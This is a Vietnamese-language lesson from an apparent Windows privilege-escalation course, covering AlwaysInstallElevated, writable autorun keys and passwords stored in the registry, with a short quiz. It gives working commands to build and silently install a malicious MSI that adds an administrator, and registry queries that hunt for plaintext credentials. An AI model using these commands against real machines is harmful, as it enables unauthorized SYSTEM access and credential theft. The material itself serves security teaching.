# 4. Registry & MSI

<div class="muc-tieu">

**Sau bài này bạn sẽ:** khai thác `AlwaysInstallElevated`, các khóa autorun/registry ghi được, để chạy code với quyền cao.

</div>

## AlwaysInstallElevated

**Cơ chế:** nếu hai khóa registry này cùng bật (`= 1`), *mọi* gói `.msi` sẽ được cài với quyền **SYSTEM**, kể cả khi user thường chạy. Một cấu hình tiện cho admin nhưng là lỗ hổng leo quyền kinh điển.

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Nếu cả hai trả về `0x1`:

### Ví dụ khai thác

```powershell
# Tạo một .msi độc (trên máy tấn công) — vd thêm user admin
msfvenom -p windows/x64/exec CMD="net localgroup administrators you /add" -f msi -o eo.msi
# Trên máy nạn nhân, cài — nó chạy bằng SYSTEM:
msiexec /quiet /qn /i C:\Windows\Temp\eo.msi
```

PowerUp cũng tự kiểm tra và khai thác:

```powershell
Import-Module .\PowerUp.ps1
Get-UnattendedInstallFile ; Get-RegistryAlwaysInstallElevated
Write-UserAddMSI       # tạo sẵn MSI thêm user
```

## Autorun & khóa registry ghi được

**Cơ chế:** các chương trình chạy khi khởi động/đăng nhập được liệt kê trong các khóa `Run`. Nếu bạn ghi được khóa đó (hoặc ghi đè file nó trỏ tới), bạn chạy code khi một người quyền cao đăng nhập.

```powershell
# Liệt kê autorun
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
# Kiểm tra quyền file mà autorun trỏ tới (accesschk) — nếu ghi được, thay file
accesschk.exe /accepteula -wvu "C:\Program Files\Autorun App\app.exe"
```

## Credentials trong registry

Mật khẩu hay bị nhét trong registry:

```powershell
# AutoLogon (mật khẩu lưu dạng plaintext)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
# VNC, PuTTY sessions, SNMP... — săn rộng:
reg query HKCU /f password /t REG_SZ /s
```

::: tip Ví dụ: AutoLogon → shell ngay
Nếu `DefaultPassword` có giá trị, bạn có credential của tài khoản tự đăng nhập (thường là admin cục bộ). Dùng nó với `runas` hoặc WinRM để chạy với tư cách tài khoản đó — không cần khai thác gì thêm. Credential lộ luôn là đường ngắn nhất.
:::

## Chứng minh

Trên máy Windows, kiểm tra `AlwaysInstallElevated`. Nếu bật, tạo MSI và lên SYSTEM.

**Câu hỏi vì sao:** Vì sao `AlwaysInstallElevated` nguy hiểm hơn là chỉ "tiện"?

::: details Đáp án
Nó cho phép *bất kỳ user thường nào* cài một gói `.msi` tùy ý với quyền SYSTEM. Kẻ tấn công chỉ cần tạo một MSI độc là lên SYSTEM — không cần lỗ hổng nào khác. Tiện ích cho admin trở thành một đường leo quyền mở toang. Khắc phục: không bao giờ bật cả hai khóa này qua GPO.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. <code>AlwaysInstallElevated = 1</code> (cả HKCU và HKLM) nghĩa là gì?</p>
<ul class="mcq-opts">
<li>Chỉ admin cài được phần mềm</li>
<li data-correct="true">Mọi gói .msi được cài với quyền SYSTEM, kể cả do user thường chạy</li>
<li>Windows Update bị tắt</li>
<li>MSI bị cấm hoàn toàn</li>
</ul>
<div class="mcq-exp">

Tạo một MSI độc rồi `msiexec /i` → chạy bằng SYSTEM. Cần cả hai khóa cùng bật.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Bạn tìm thấy <code>DefaultPassword</code> trong khóa Winlogon. Ý nghĩa?</p>
<ul class="mcq-opts">
<li>Đó là mật khẩu BIOS</li>
<li data-correct="true">Credential AutoLogon dạng plaintext — thường của admin cục bộ, dùng ngay được</li>
<li>Vô dụng vì đã mã hóa</li>
<li>Là mật khẩu Wi-Fi</li>
</ul>
<div class="mcq-exp">

Credential lộ là đường ngắn nhất: dùng với `runas`/WinRM để chạy như tài khoản đó, không cần khai thác thêm.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao khóa autorun ghi được lại nguy hiểm?</p>
<ul class="mcq-opts">
<li>Vì nó làm máy chậm</li>
<li data-correct="true">Ghi được khóa/file autorun → chạy code khi một người quyền cao đăng nhập</li>
<li>Vì nó xóa file hệ thống</li>
<li>Vì nó tắt mạng</li>
</ul>
<div class="mcq-exp">

Giống cron trên Linux: code của bạn được một tiến trình/người quyền cao thực thi theo sự kiện (đăng nhập/khởi động).

</div>
</div>

→ Tiếp theo: [5. UAC bypass](/windows-privesc/uac)
